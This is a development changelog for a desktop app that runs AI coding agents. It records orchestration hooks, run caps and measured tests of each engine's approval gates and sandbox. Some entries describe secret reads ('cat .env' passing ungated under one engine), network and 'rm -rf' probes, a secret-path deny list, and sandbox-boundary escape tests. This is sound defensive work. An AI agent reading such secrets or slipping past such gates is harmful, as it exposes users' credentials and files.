`prova:runner-version` and `prova:doc` all green before and after.

## 1.5.7 - the Run is documented at the state each of its sides actually reached

Documentation only, block **B8** of [`docs/code/RUN-20260910.md`](docs/code/RUN-20260910.md).

**What the block asked for was "the Run is documented as shipped", and half of it is not
shipped.** Measured on 11/09/2026 before writing a line:

| side | where it is |
|---|---|
| B4 the endpoint, B5 the screen, B6 the model tier, B7 the history | **merged**, SHVIA-WEB `2.110.254` → `2.110.258` |
| B0 the runner's turn errors, B2 the `stop_request`, B3 the bridge caps | open PR, [shvia-desktop #5](https://github.com/samirhvbr/shvia-desktop/pull/5) |
| B1 the NDJSON protocol | open PR, [shvia-code #1](https://github.com/samirhvbr/shvia-code/pull/1) |
| the route item | open PR, [shvia-rota #1](https://github.com/samirhvbr/shvia-rota/pull/1), and it is **T35**, not the T33 the plan still named |

So the documentation says that, and not "shipped". A document that claims a feature is in
people's hands when the client half is still in review is the `CANAL-WHATSAPP` failure of
§10 with the sides swapped: whoever reads it decides with confidence, and is wrong.

- `docs/funcionalidades.md` gains the Run as its own phase, with what a person can do
  today and what is still behind a PR.
- **ADR-034** leaves *Proposed* for **Accepted**, scoped: accepted and in production for
  the server and the page; the runner side in PR; and **Q5 stays open** — no default
  orchestrator profile until B9 measures five real runs, which is the one thing the ADR
  said would decide it.
- The run mockup is marked approved, with the versions the screen was built against.
- The plan's status line stops saying B4 to B7 are "in review" and records the three
  follow-up PRs the reviews of those blocks produced.


## 1.5.6 - the plan records block B7 as in review

Documentation only. `docs/code/RUN-20260910.md` ticks B7 (the Histórico groups turns by
run — [SHVIA-WEB #122](https://github.com/samirhvbr/shvia-web/pull/122), stacked on #121) and
records the three edges building it settled: the arming question is written before the run's
start row and belongs to the run; a run without an end row says so instead of showing zeros;
an end whose start is on the older page is a group with its numbers and nothing inside.
ADR-034 gets its "in review" line for B7; the state note follows. Six version carriers moved
together.

## 1.5.5 - the plan records block B6 as in review, in two stacked pull requests

Documentation only. `docs/code/RUN-20260910.md` ticks B6 (the orchestrator can be a gateway
profile — [SHVIA-WEB #120](https://github.com/samirhvbr/shvia-web/pull/120), the model tier, stacked on #110; [SHVIA-WEB #121](https://github.com/samirhvbr/shvia-web/pull/121), the
Orquestrador pill and the project pin, stacked on #114) and records what building it settled:
the profile is consulted only where the rule stopped on a question or a handoff, every
failure falls on the human signed by the rule, and the pin lives on the project. ADR-034 gets
its "in review" line for B6; the state note follows. Six version carriers moved together.

## 1.5.4 - the runner keeps the tail of a long last message, where the decision lives

`claude-runner/parada.mjs` cut `last` at 4,000 characters keeping the HEAD. The execution
contract asks the coder to end with `RUN_DONE:`/`NEEDS_INPUT:`, and the orchestrator's rule
reads the closing paragraphs for the question or the handoff — the head is the report, the
tail is the decision. The skeptical panel of 10/09/2026 on the classifier
([SHVIA-WEB #110](https://github.com/samirhvbr/shvia-web/pull/110)) measured it: a closing
summary over 4,000 characters flipped every tier (marker, question, irreversible action) to
CONTINUE. The cut now keeps the tail, and the test asserts the marker survives it. The page
side (SHVIA-WEB #114) stops forwarding this field at all when it holds the full text.

## 1.5.3 - the shim exposes a native notification the page can raise

`window.__shviaCode.notify({title, body})`: fire-and-forget, no reply, the bridge token
attached like every other message. The `notify` action already existed in Rust (ADR-011)
but only the shell's own notification poll could reach it: the Rust side drops any message
without `__t`, and the page has no way to attach the token except through the shim. The
Run's gate card ([SHVIA-WEB #114](https://github.com/samirhvbr/shvia-web/pull/114), block
B5) posted to the native handler by hand — which never reached the shell, and which the
web's `prova-voz-passa-pelo-token` guard refuses (finding F-16: the native handler is
reachable from every frame, the shim only from the page that carries the token). Presence
of the method is the capability flag, the same design as `recursos`. `docs/funcionalidades.md`
records it.

## 1.5.2 - the plan records block B5 as in review, built on the owner's five answers

Documentation only. `docs/code/RUN-20260910.md` ticks B5a, B5b and B5c (the run state
machine, the screen and the transcript rows — [SHVIA-WEB #114](https://github.com/samirhvbr/shvia-web/pull/114))
and records what building them settled: the Stop hook is installed on every Claude
session of a shell with `recursos.run`, the page answers `stop` at once on a normal turn,
the execution contract and the default sentence became catalog keys. ADR-034 gets its
"in review" line for B5 and names the two answers that differ from the recommendation
(Q2: the gate card has a third exit; Q3: US$ 10). The state note follows.

## 1.5.1 - the plan records block B4 as in review, and the decision it refined

Documentation only. `docs/code/RUN-20260910.md` ticks B4 (the orchestrate endpoint,
rule tier, in review in SHVIA-WEB) and records the two things building it changed in the
contract of §4.2: markers come before the caps, and a request for permission to proceed
continues while a choice stops. ADR-034 gets the same line under "In review".

## 1.5.0 - the bridge carries the run caps to the runner and declares the capability

Block B3 of `docs/code/RUN-20260910.md`. `spawn` reads the page's `autonomy` object
(`{stopByHost, maxIterations, maxCostUsd}`) and, on the Claude engine only, turns it
into `--parada host`, `--teto-iteracoes N` and `--teto-custo X` through
`argumentos_da_run`, a pure mapper with three tests: no object → no flag (yesterday's
page spawns exactly what it spawned); the armed run → the three flags; an invalid cap
(0, negative, a word) is dropped, never coerced — `maxTurns: 0` would end every turn
before it started with the screen showing a run that "ran".

The shim declares `recursos.run: true`. Presence, never a version number: a new page on
an old shell reads the absence as "no" and continues between turns only, which works on
every shell, the same design as `recursos.imagem` and `recursos.conta`.

`cargo test` was not run in the environment that wrote this (no Tauri system libraries);
`rustfmt` parses the file and CI runs the tests.

## 1.5.0 - the Claude runner asks the host before ending a turn, and takes the run caps from the command line

Block B2 of `docs/code/RUN-20260910.md` (ADR-034). Minor bump: a new runtime capability
of the engine, off by default.

**`--parada host`** installs the SDK `Stop` hook. When the model wants to end a turn, the
runner emits a `stop_request` (`id`, `iteration`, `last` cut at 4.000 characters,
`reason`), **blocks**, and does what the host answers: `continue` becomes the hook output
`{decision:'block', reason}` — the model goes on in the same context, with the host's
message as its reason — and `stop` becomes an empty output, the turn ending exactly as
it always did. No answer in 60 s → `stop`; stdin closed → `stop`. The runner never
decides; the page does, on behalf of the server's orchestrator. Without the flag the
hook is not installed and no `stop_request` ever leaves the process — a host that does
not know the event never receives it (SHVIA-CODE 0.11.21, `embedding.md`).

**`--teto-iteracoes N` and `--teto-custo X`** go straight to the SDK (`maxTurns`,
`maxBudgetUsd`), only when positive numbers. A hit cap comes back as `error_max_turns` /
`error_max_budget_usd`, which 1.4.39 already turns into `warn` + `turn_done`.

**`stop_hook_active` is deliberately not a latch.** It turns true on the second stop and
never goes back, so the documented `if (stop_hook_active) allow` would give one
continuation and end the run. Who limits is the host — the `loop-work` skill learned
this first.

The handshake lives in `claude-runner/parada.mjs`, pure, with 11 tests in
`parada.test.mjs`; `npm run prova:politica` now runs both runner test files, so CI
covers them without a workflow change. `prova:runner` (35 rules) and
`prova:runner-version` unchanged and green. Not run against a live login.

🔴 One defect caught by the proof before it shipped: `esperarDecisao` armed the timer
before registering the resolver, so a ceiling that fired at once found no request and
the promise never settled. The test's instant timer hung; the order is now resolver
first, timer second.

## 1.4.39 - the Claude runner reports the turn errors the SDK actually emits

Block B0 of `docs/code/RUN-20260910.md`, the one the plan found while reading the code.
`traduzirMensagem` only emitted `error` on a `result` whose `subtype` was `"error"`, and
the pinned SDK (0.3.258) never emits that subtype on a `result`. 📋 Measured in the type
declarations: a turn that dies on an API error arrives as `success` with `is_error: true`
and the text in `result`; the other endings arrive as `error_during_execution`,
`error_max_turns`, `error_max_budget_usd` or `error_max_structured_output_retries`, with
the list in `errors`. None matched, so a 401 closed the timeline as `usage` +
`turn_done` — no error line. The family of defect this runner's proof exists to catch:
the error that does not err.

**What changes on screen.** `success` + `is_error` and the `error_*` subtypes now draw
the error line with the SDK's own text. The two caps (`error_max_turns`,
`error_max_budget_usd`) are **not** errors: they are the runner stopping where it was
told to, so they come out as `warn` — the shape `anna` uses for its own round cap — and
the turn closes normally. Nothing sets those caps yet; block B2 will, and this is what
keeps a hit ceiling from being silent.

🔬 **Proved by reversal.** Five rules entered `scripts/prova-montar-prompt.mjs` first
and were run against the unfixed runner: four red (`success`+`is_error`,
`error_during_execution`, and the two caps), one green (a clean `success` stays clean).
With the fix, 35 rules green; `node --check`, `prova:runner-version` and
`prova:politica` unchanged. The old rule for a literal `subtype: "error"` stays green
too — the new branch treats any non-`success` subtype as an error, so the file's own
contract is not broken by the fix.

Not reproduced live: this environment has no Claude Code login. The proof runs the real
function extracted from the file, as it always has.

## 1.4.38 - the state note opens the Run front and points at its plan

`.continue/estado-atual.md` gains the Run as an open front, pointing at
`docs/code/RUN-20260910.md`, and its header moves to this version so the freshness ruler
(`prova:doc`) measures the file as current. Nothing else in the note changes.

## 1.4.38 - ADR-034: the Run is a posture of the turn, and the orchestrator is a gateway profile

The decision record behind `docs/code/RUN-20260910.md`. Four decisions: the Run adds a
posture (Autonomia) next to Aprovação instead of a mode; three tiers where the first and
the last are code (rule → optional orchestrator model → human); the orchestrator is a
gateway profile chosen independently of the coder, audited like any inference; and the
server decides while the page carries, so the Claude runner keeps holding no ShvIA key.
Four alternatives rejected with the reason, including "a second chat reading the first"
and "the run survives a closed desktop" (that is a workspace mission, another front).

## 1.4.38 - the Run in Code mode: design, contracts and build plan, with the proposed screen

Documentation only. `docs/code/RUN-20260910.md` answers, in the code as it is on
10/09/2026, the eight questions the orchestration proposal asked (where a turn ends, who
sends the next one, what survives a restart), lists what is reused instead of rebuilt
(`loop-work`, the gate handshake, the page's queue, the SDK caps, anna's cast, the
workspace mission), and specifies the contracts: the `stop_request` NDJSON event, the
`POST /api/v1/code/orchestrate` endpoint with its tiers, the page's run state machine,
the two new `code_turns` kinds, the execution contract and the runner flags. The build
plan is ten blocks written as queue lines, each with its proof and commit subject.

🔴 **The finding that opens the plan:** `claude-runner.mjs:385` only emits `error` on a
`result` with `subtype === "error"`, and the pinned SDK (0.3.258) never emits that
subtype on a `result` — the real ones are `error_during_execution`, `error_max_turns`,
`error_max_budget_usd` and `success` with `is_error`. Today an API error ends a turn as
`usage` + `turn_done`, with no error line. Read in the type declarations, not reproduced
live; it is block B0, and it ships before anything else.

`docs/code/modo-code-run-mockup.html` is the proposed screen, built on the real tokens
and classes of `code-mode.css`, in three states: running, stopped on a decision of yours,
done. Values on the screen are examples.

## 1.4.37 - the gate table is a property of a CLI+model pair, and one cell diverges between pairs

Documentation only. Three corrections to `docs/code/MOTOR-CODEX-20260909.md`, all measured
on 09/09/2026 against an isolated `codex-cli 0.153.4` (`npm --prefix`; the global install
stayed at `0.142.4` and the runner was not touched).

**The table is of a PAIR, not of "Codex".** Seven of eight cells reproduce exactly on the
newer CLI. One diverges: `curl` **fires a card** on `0.153.4` + `gpt-6-astra`, where
`0.142.4` + `gpt-5.3-codex-spark` ran it sandboxed and died on DNS with no card.

🔴 **Which variable causes it cannot be measured, and will not be.** `0.142.4` does not
know `gpt-6-astra` — no model metadata, backend `400`, the turn dies before any tool — and
`0.153.4` no longer lists `gpt-5.3-codex-spark`. **Each CLI only runs its own era's
catalogue**, so no cell exists where one variable moves alone. The disambiguating
experiment does not exist; this is not a gap to fill later. The *effect* is identical in
both pairs — nothing leaves — which is why the pill now states the effect
(`shvia-web 2.110.232`).

**The environment note becomes dated history.** The catalogue behind the `404` is gone:
`model/list` now answers `gpt-6-astra` (default), `gpt-5.6-sol`, `gpt-5.6-terra`,
`gpt-5.6-luna`. Neither `gpt-5.5` nor `gpt-5.3-codex-spark` appears. 📋 The hypothesis that
closes the mystery, consistent but unconfirmed: the `404` was this rollout — a model listed
as available and default while the backend had already moved past it.

**And how each cell was READ is now on the record.** This machine's `grep` is `ugrep
7.8.4`, where a negated class with bounded repetition (`[^,]{0,50}`) exceeds its complexity
limit: error on stderr, **nothing** on stdout, and `LC_ALL=C` does not help. Piped into
`grep -c` that reads as `0` — indistinguishable from "it did not happen". Twice today an
empty turn nearly became "no card". Cells read by parsing the NDJSON as JSON are marked
🧪; those are the ones to trust without re-running.

## 1.4.36 - the missing tool_call was the measuring script, and the doc says so instead of staying silent

An earlier revision of `docs/code/MOTOR-CODEX-20260909.md` reported, as "observed once,
unexplained", that a run had produced no `tool_call`/`tool_result` — raising the
possibility of a command running without appearing in the Code timeline. Combined with
the measured fact that Codex does not gate a secret read, that would have meant *"it reads
`.env` and leaves no trace on screen"*.

**It does leave a trace. The defect was in the instrument.**

Chased against the raw wire (`SHVIA_CODEX_DEBUG=1`), three hypotheses and all three fall:
the runner does filter `item/started`, but `commandExecution` **is** on its list;
`item/started` **does** arrive, once, with exactly that type; and both `tool_call` and
`tool_result` are emitted, with id, name and arguments. The two runs that appeared to show
the absence were read through a summariser printing only `gate_request` and `tool_call`,
and through a `grep` that died of pattern complexity and returned empty — **empty output
read as absence**.

The note is **corrected in place, not deleted**. A document that describes a defect that
does not exist is worse than no document, but deleting the line silently invites the next
person to rediscover the same non-defect. What stays is the distinction the chase
produced: a secret read is **not gated**, and it **is** recorded. Only the first is a gap,
and the engine pill already says so.

## 1.4.35 - the Codex runner names the secrets it is about to read without asking

Slice 4, and it closes the only measured gap between the two engines — not by gating,
which Codex does not allow, but by **saying so before the first turn**.

`claude-runner` refuses to read `.env`, `.git/`, keys and credentials at every approval
level, through `caminhoProibido` in `politica.mjs`. Codex reads them and hands back the
value with no card: measured on 09/09/2026, `cat .env` returned the contents and no
`gate_request` was ever emitted. No configuration changes that — `config/read` exposes
only `approval_policy`, `approvals_reviewer` and `shell_environment_policy`, and
`execpolicy` exists solely as an amendment Codex proposes. The runner cannot reach it
either: it learns of a command from `item/started`, which arrives once the command has
begun.

So it scans the project root at start-up and names what it finds.

**The list is IMPORTED, never copied** — `import { caminhoProibido } from
"../claude-runner/politica.mjs"`. It was already exported, so nothing had to change on
that side. Two copies of a secret list diverge the day somebody adds a pattern to one of
them, and the copy left behind stays green while protecting nothing; the ruler therefore
asserts the **import**, not the behaviour, and fails if the function is ever pasted in
here.

🔴 **`warn`, never `exit`, and the difference is of nature rather than severity.** A
sandbox that does not hold *breaks the engine's guarantee*, so it refuses to start
(`SAIDA_SANDBOX_NAO_CONFIRMADO`). A `.env` in the folder is a **normal project
condition** — nearly every project has one. Refusing to start over it would make the
engine unusable and teach people to ignore the warning, which is the worse of the two
outcomes.

The warning is emitted **before `ligarEntradaDoHost()`**, in the same window as the
sandbox ruler: a warning that arrives after the first `cat .env` is not a warning, it is
a record. Same lesson as the guard a flow can outrun.

Scope is deliberate and written down: root level only, stopping at 200 entries and 5
findings. It is a warning, not an audit, and it runs on every spawn — a recursive sweep
of a monorepo would hold the start-up to find what the first dozen already showed.

`install.sh` now carries `politica.mjs` into the layout the import expects. Forgetting
that line ships a runner that does not load, which is how `claude-runner` broke once; the
installer's load proof catches it.

Reversion-proven: a project with `.env` gets the warning naming it, a project without gets
nothing.

## 1.4.34 - the bridge learns the codex engine, and a refused start stops being "engine unavailable"

Slice 2. `code_bridge.rs` can spawn `codex-runner`, and the engine decision now lives in
**one** place.

### Two binary tests became one map

`engineStatus` did `if base == "claude" { "claude-runner" } else { "anna" }` and `spawn`
repeated the same comparison on its own. With two engines that worked by accident:
anything that was not `claude` could only be `anna`, so they had no way to disagree.
**With three, two independent binary tests describe four states**, and one of them is
"the page asked for `codex` and the bridge spawned `anna`" — silent, because `anna` comes
up normally and only the behaviour gives it away. `motor_do_engine` is now the single
answer, and each engine carries its own missing-binary sentence pointing at its own
installer.

### `exited` stopped being mute

The bridge learned of a death from stdout closing and emitted `{type:'exited'}` with
nothing else — enough while every engine dies for one reason. `codex-runner` dies for
**two**: the turn ended, or it refused to start because the sandbox did not hold. The
second is exactly what has to reach the screen.

`Sidecars::colher` now reaps the child and returns its exit code, removing under the lock
and waiting outside it (the same discipline `kill_label` already had, for the same
reason: `wait()` blocks and would hold the global mutex). Exit **3** becomes the named
state `sandbox_nao_confirmado`, and it is deliberately *not* folded into "engine
unavailable": the binary exists, answered, and declined to serve. Counting that as
absence would tell the user to reinstall what is already installed while the real
problem — the engine's guarantee does not hold on this machine — appears nowhere.

`is_current` is gone; `colher` subsumes it, including the generation guard that keeps a
dead session's thread from knocking down the one that just replaced it.

### Proven by running, not by compiling

Five unit tests plus a live smoke (`--ignored smoke_codex`) that drives the real
`codex-runner` through the same `motor_do_engine` → `resolve_bin` → `Command` path the
spawn uses. Two of the unit tests spawn real processes: one exits 3 and must be read as
3, the other proves an old generation stays silent after a respawn.

Compilation green does not count here, and this front proved it six times.

**And one of those rulers runs in CI**, because `#[ignore]` covers the choreography but
leaves the *common* failure uncovered: the runner not installed, or installed under the
wrong name. `claude-runner`'s installer once shipped broken by forgetting a file in its
`cp`, and the symptom was a dead engine on the user's first turn — far from the cause.
CI now runs `codex-runner/install.sh` (no network, no npm, no login: it copies files and
falls back to the repo's schema copy when `codex` is absent) and the ruler checks that
`resolve_bin` finds it and `--version` answers. Reversion-proven: uninstall the wrapper
and it goes red with the command to fix it.

## 1.4.32 - the Codex runner validates its own payloads, and the sixth defect was in its first line
## 1.4.33 - the Codex runner validates its own payloads, and the sixth defect was in its first line

`esquema.mjs` checks every outgoing request against Codex's generated schema before it
reaches the wire — the one document in this runner its author did not write. Unknown
properties are errors even where the schema omits `additionalProperties: false`: for a
payload we SEND, a field the server does not know is a typo, a rename or a guess.

**It found a sixth defect on its first run, and that one invalidated a day of
measurements.** The runner had been sending `sandboxMode` to `thread/start` since its
first line. The field does not exist — it is `sandbox` — so the server discarded it in
silence. The policy this engine believed it was setting was never set, and every earlier
observation described Codex's *default*. **A wrong field does not fail; it vanishes.**

Two conclusions flipped once the field was right, and both tables were rewritten:

- **Network is not gated, it is BLOCKED.** The earlier card came from the default
  sandbox. Under `workspace-write`, `curl` runs inside the sandbox and dies on DNS with
  nobody asked. Nothing leaves — and nothing is shown either.
- **The boundary is the sandbox's writable set, not the project.** `workspace-write`
  includes `/tmp`, so a turn writes there with no card. Measurement M only reproduced
  once its target moved to `$HOME` — the same `/tmp` trap that had already broken the
  startup ruler's probe earlier the same day, in a different instrument.

Measured and unchanged: `rm -rf` gets a card (Codex gates destructive commands itself,
which an earlier version of the doc denied), writes inside the project do not — matching
`claude-runner` on Auto — and a write to `$HOME` gets a card whose rejection holds.

🔴 **The one gap that stays: `cat .env` is not gated.** `claude-runner` blocks a secret
read at every level through `caminhoProibido()`; Codex hands the value back. This runner
cannot close it — `item/started` arrives after the command begins — and there is no
execpolicy surface to force a prompt: `config/read` exposes only `approval_policy`,
`approvals_reviewer` and `shell_environment_policy`, and `execpolicy` exists solely as an
amendment Codex proposes. That "never" is now measured rather than assumed.

`install.sh` **regenerates** the schema from the Codex actually installed
(`codex app-server generate-json-schema`), falling back to the repo copy only for an
older CLI — and printing which one it used. A vendored schema goes stale on the next
Codex release, and a stale schema in a validator rejects fields that became valid while
accepting ones that stopped being: the same "answers something plausible" failure this
guard exists to end. Keep the command, not the derived state.

Record, with every row marked 🔬 live or 📋 schema:
[`docs/code/MOTOR-CODEX-20260909.md`](docs/code/MOTOR-CODEX-20260909.md).

## 1.4.31 - the Codex engine gets a runner, one honest level and a sandbox ruler that refuses to start
## 1.4.32 - the Codex engine gets a runner, one honest level and a sandbox ruler that refuses to start

Slice 1 of a third Code-mode engine: `codex-runner/` drives `codex app-server --stdio`
and emits the same NDJSON as `anna` and `claude-runner`, so it is drop-in behind the
bridge. **Nothing in the product reaches it yet** — `code_bridge.rs` does not know the
`codex` engine and the web toggle is still two-state. Slices 2 and 3 wait on Code-mode
identity and persistence.

### 🔴 The design changed once, because the first one was inferred instead of measured

The engine was first designed on `codex exec --json` and rejected: it has no
per-action approval at all. The second design chose `app-server` **because the schema
carries `execCommandApproval` and `applyPatchApproval`** — and that inference was
wrong. A message existing in a protocol is not the same as it being sent. Measured
live, under three policies including `askForApproval.granular` with every flag set,
`echo hello` **ran with no card every time**. Codex's own execpolicy decides what is
trivially safe and an integrator cannot disable it.

What Codex does guarantee, and what measurement M proved live, is the **boundary**:
asked to write outside the workspace root it emitted `execCommandApproval` with its
own reason, the rejection held, and the file was never created.

So the engine ships with one level, **"Sandbox"**, and a promise stated with its hole:
*inside the project writes do not ask; at the boundary you get a card.* Manual/Edit/Auto
would be three labels over one behaviour — the approval pill lying three ways. The
comparison with `claude-runner`'s Auto is in the doc and is not flattering to either
side: **Auto also allows writes inside the project without a card.** Where they differ
is network egress, destructive `Bash` and secret reads, which Auto always gates.

`askForApproval.granular` was dropped with it: it needs the `experimentalApi`
capability on top of an already experimental app-server, and it changed nothing.
Paying two experimental dependencies for a guarantee neither delivers is the worst
trade on the table.

### The startup ruler, and why it took two corrections

`provarQueOSandboxSegura()` refuses to start the engine unless the sandbox actually
stops a write outside the project. It uses `command/exec`, which runs in the server
sandbox without creating a thread or turn — no inference, no turn latency, once per
spawn. Reversion-proven: sandbox on → starts; `dangerFullAccess` → exits 3 with the
reason; restored → starts.

Both corrections came from that reversion proof **failing**, and both are the point:

- The first probe wrote to the workspace's parent under `/tmp`, which
  `workspace-write` allows by design — so the ruler passed with the sandbox off.
  Always green is worse than absent, because it looks like a guard. `$HOME`
  discriminates: the user owns it, so a failure there can only be the sandbox.
- The runner read host input **before the probe finished** — `{"type":"exit"}` shut it
  down mid-probe, and a turn would have run before the sandbox was ever proven. Host
  input is now wired only after the ruler passes. A ruler the engine can outrun is
  not a ruler.

### Five defects, one signature

Found by running, not by reading: the turn ended on the `turn/start` ack (one line of
output, exit 0 — success-shaped); `usage` read a field `turn/completed` does not have
(`tokens: 0` forever); the error text was read from the wrong level and printed
`unknown error`, discarding the only copy of the diagnosis; any `error` ended the
turn, **killing a healthy one mid-reconnect** and blaming the model; and
`msg.id && msg.decision` dropped the decision for `id: 0` — the app-server numbers its
requests from zero, so the **first card of every session hung forever**, looking like a
freeze.

> **The arithmetic was right and the shape was invented**, five times. A green unit
> suite proved nothing about any of them: it asserted the shape the author made up,
> with data made up in the same shape. Slice 2 validates payloads against the 39
> generated schema files before sending — that is what these five cost.

Full record with provenance marks (🔬 live / 📋 schema):
[`docs/code/MOTOR-CODEX-20260909.md`](docs/code/MOTOR-CODEX-20260909.md).
## 1.4.31 - the About window reads the server version again, and the compatibility gate wakes up

**Seen by the owner on 09/09/2026**, in this client's About window:
`ShvIA servidor —`. The row was there and empty, and finding out why turned up a
second consumer of the same broken source that matters more than the row.

### Why it was empty

Two sources, and **both are absent on the screen the owner was on**: the footer
`.account-mini__version` exists only in the chat screen's Blade, and the window
was on `/painel`; and the live source was `GET /api/v1/health`, which answers
**401** in production because `HEALTH_TOKEN` is set there. Measured against
`ai.shvia.org`. That is why the field looked intermittent rather than broken.

### 🔴 The gate was dead, and nothing said so

`VERSION_GATE_JS` reads `clients.desktop` from the same endpoint to warn a shell
older than the server's `min_version` (D6 / ADR-018). It treats a non-ok response
as *"old server → no-op"* and returns quietly — so since `HEALTH_TOKEN` was
switched on, that gate has been **protecting zero** in production. A shell below
the minimum would never see the notice, and the silence was indistinguishable
from "you are up to date".

### What changed

Both consumers now call `GET /api/v1/version` (ShvIA 2.110.226), authenticated
with the same Bearer the web app uses, falling back to `/api/v1/health` for a
server older than that route — where it is still public, which was the premise
when this code was written.

**The helper is duplicated on purpose, and the duplication is guarded.** The gate
and the modal are separate injected IIFEs; neither sees the other. So
`versaoDoServidor` exists twice between markers, and
`as_duas_copias_do_helper_sao_identicas` extracts both and demands they match byte
for byte — fixing one and forgetting the other goes red here instead of in
production. A second test asserts both ask for the new route first: presence of
the new one, not absence of the old, because `/health` is still the legitimate
fallback.

Proven by reversion: making the copies differ reddens the first test; pointing the
modal back at the old route alone reddens the second.

Entradas no formato da mensagem de commit (`versão - comentário`, AGENTS.md),
mais recente primeiro. É daqui que a skill COMMITTER tira a mensagem (AGENTS.md §PS).

## 1.4.30 - the archived proposal points at its diagram by the name the diagram has here

The proposal was renamed when it moved out of the route repository on 08/09/2026
(`claude-account-profiles.md` → `CONTAS-CLAUDE-proposta-20260905.md`), and the `.svg`
beside it was renamed with it. The image reference in the body kept the old name, so the
diagram rendered as a broken image — the archived reasoning lost the picture that carries
half of it.

The header note added during the move already used the new name, which is why the header
looked right while line 45 did not. Renaming a file and rewriting the links that point *at*
it is one move; the links *inside* it are a second one, and this is the half that was
missed.

## 1.4.29 - `npm run contas` registers the accounts this machine already has

The Settings screen is the destination; this is the step before it, and it is meant to be
thrown away when that lands. 1.4.28 made a credential profile expressible and nothing in the
product writes one — the alternative was hand-editing JSON.

It asks the **shell** which of its functions switch Claude account, exactly as the native
side does, and applies the same narrow rule to their bodies: one literal assignment, quoted
or not, expanding inside `$HOME` with nothing but `$HOME` or `~`. Anything computed is
dropped, never guessed. It reads no credential and creates no directory.

**Two refusals, and both are the point:**

- 🔴 **An app older than 1.4.28.** Before that the `var` field does not exist, so a
  credential profile would be applied as `CLAUDE_CONFIG_DIR` — handing the client a blank
  configuration home while the screen keeps naming the account the person picked. Writing
  would look like it worked and break the next turn. The version is read from the installed
  bundle, and the comparison was checked on eight values either side of the boundary.
- 🔴 **The app open.** It rewrites the registry when the account changes, so a write now
  would be lost without a trace.

It **merges**: an entry written by hand survives, and so does a label the person edited —
the default label is the alias, and this code has no business inventing a nicer one.

Nothing is written without `--aplicar`; the bare run prints what it found and the file it
would produce.

**A régua do F-22 cobrou no caminho, e a medição vale registrar.** O bump para 1.4.29 cruzou
a tolerância de 25 patches e a `prova:doc` reprovou o `.continue/estado-atual.md`, que dizia
1.4.3 no cabeçalho — e **1.1.19 no corpo**, dezoito versões atrás do cabeçalho já atrasado.
Quarto saneamento manual do mesmo arquivo. A régua mede o cabeçalho e o corpo estava pior:
ela pega a distância, não a mentira, e neste caso a distância bastou.

## 1.4.28 - a profile says which variable it switches accounts with, and the shell is asked instead of the person

The owner's answer to the account proposal was *"a mais fácil e menos problemática ao
usuário"*. Measured, that is neither typing a path nor renaming aliases: it is asking the
shell, which answers in half a second and imposes no convention.

### `var`, and why the pair is the answer

A profile now records **which** variable it sets. The two are not interchangeable:
`CLAUDE_CONFIG_DIR` moves the whole configuration home, `CLAUDE_SECURESTORAGE_CONFIG_DIR`
moves the credential key and leaves the configuration shared. Storing a directory and
guessing the variable runs a turn under a configuration nobody chose — and on macOS hands
the client a blank home while the screen keeps naming the account the person picked.

Absent means `CLAUDE_CONFIG_DIR`: a file written before the field describes the original
mechanism, and reading it as anything else would change what every entry in the fleet means
on upgrade. Present but unrecognised is **not** a default — the entry is dropped.

🔴 **`cli_config` had to learn the difference too.** "Connect my CLI" writes `settings.json`
into the profile's home, and a securestorage profile **has no home of its own** — that is the
point of it. Writing there would put the file where the client never reads: the silent no-op
1.4.19 fixed for the other kind. Its destination is the shared home, which is the one it
actually uses.

### Detection: `claudeAccountsDetect` and `claudeAccountAdd`

The shell is asked which of its functions set a Claude account variable, and answers with
`{alias, var, dir, disponivel}` per candidate. Registration goes by **alias**.

⚠️ **A deliberate gesture, never the boot path.** The seed uses `is_dir()`, free and per
launch; this starts an **interactive** shell, which sources the person's own config.

🔴 **The fence moved in one direction only.** The path **leaves** for the screen, because
that is the only way the person can check the resolution picked the right account before
registering. What the page still cannot do is **send** one: registration carries the alias
and the native side resolves it on that same call. A compromised page that could name a
directory would point the agent's credentials wherever it liked.

**What is accepted from a function body is narrow on purpose:** a literal assignment,
quoted or not, expanding inside `$HOME` using nothing but `$HOME` or `~`. Anything computed
is dropped, never guessed — evaluating someone's shell is the line this module does not
cross.

**Proofs (93 Rust tests, was 88):** each profile sets the variable it declares; the long
variable name is not read as the short one it contains — the mistake that would classify
every credential profile as a configuration profile, invisibly; a computed, outside-`$HOME`,
empty or absent value is discarded; unquoted and `~` forms are accepted; and the parser reads
the shape the owner's Mac actually answers, captured from `zsh -ic 'whence -f claude-me'`.

**Not in this delivery:** the Settings UI. The native half is what makes the accounts
reachable at all — without it any screen would be decorative.

## 1.4.27 - the Claude Code engine gets a runbook, and the account proposal gets the owner's answer

**Why now.** On 08/09/2026 the engine was diagnosed from scratch on a machine it had never
run on. Three hypotheses were tried and discarded — a packaging regression, a GUI
environment problem, an SDK that needed its own token — before the real cause, and every one
of those steps was reproducible from the first minute. The owner asked for it to be written
down so the next machine does not pay the same evening.

### `docs/code/MOTOR-CLAUDE-DIAGNOSTICO.md`

Symptom first, and it opens with the one command that splits the problem in two:
`claude -p "responda apenas: ok"`. If the official client refuses too, the app is not the
suspect — and that single line would have saved the whole detour.

Then, per symptom: which **slot** each way of logging in writes to (the default one is the
only one the app reads, and a named account answering in the terminal proves nothing about
the app); why `claude-runner não encontrado` is an optional install and never a packaging
regression; why the account picker showing one entry is the seed working as written rather
than a regression; the end-to-end probe through the runner; and the environment workaround
with the cost it carries — the screen naming one account while another pays.

It points at [CONTAS-CLAUDE.md](docs/code/CONTAS-CLAUDE.md) for the mechanism instead of
repeating it.

### The proposal has the owner's answer to Question 2

*"tinha que ficar em configurações"*, with a field per account taking the alias name.
Recorded in `.continue/contas-claude-macos.md`, with what was measured about it:

- 🔴 **The alias cannot be executed.** `whence -w` says both are shell **functions**, so
  there is nothing to exec; and the body ends in `exec claude "$@"`, which launches the
  interactive CLI rather than the runner the app speaks NDJSON to. Typing `claude-me` in a
  field can never mean "run this".
- **What it contributes is one line**, and the shell hands it over when asked
  (`whence -f`). So the field takes the alias and the app resolves it **once**, at
  registration, into the variable and directory pair that gets stored — never the alias name.
- The second idea, canonical names (`claude-personal`/`claude-business`) seeded
  automatically, is recorded with the trap in it: it is today's weakness moved one level,
  and it leaves empty exactly the machine that produced this document. Both, then — the
  convention as the free default, the field as what stops it being coercive.

## 1.4.26 - the Claude Code account proposal is archived beside the document it became

`docs/code/CONTAS-CLAUDE.md` said it *"supersedes the proposal of 05/09/2026 that
circulated outside the repository"* — and the proposal sat, ignored by git, in the umbrella
`.continue/` of `~/x/SHVIA` (the `shvia-rota` repository, whose allowlist never named it).
A document that only exists on one disk is not superseded; it is one `rm` from gone.

